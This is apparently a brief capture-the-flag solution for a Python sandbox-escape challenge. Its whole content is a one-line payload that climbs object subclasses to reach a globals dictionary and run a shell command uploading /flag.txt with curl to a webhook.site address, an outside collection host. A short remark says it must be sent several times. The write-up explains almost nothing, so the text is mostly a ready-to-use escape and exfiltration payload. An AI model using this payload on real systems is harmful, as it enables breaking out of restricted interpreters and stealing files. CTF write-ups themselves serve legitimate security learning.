# solution

I'm sure there's loads of ways to solve this. I just used a pretty good payload for sandbox escapes and it worked without any modification:

```python
list(map(int(1).__class__.__base__.__subclasses__().pop(140).__init__.__globals__.popitem().__getitem__(1), ['curl -T /flag.txt https://webhook.site/1bdd2624-5c36-457f-b9be-3ed75badaeb0', '']))
```

Must be spammed a few times to pop the right value.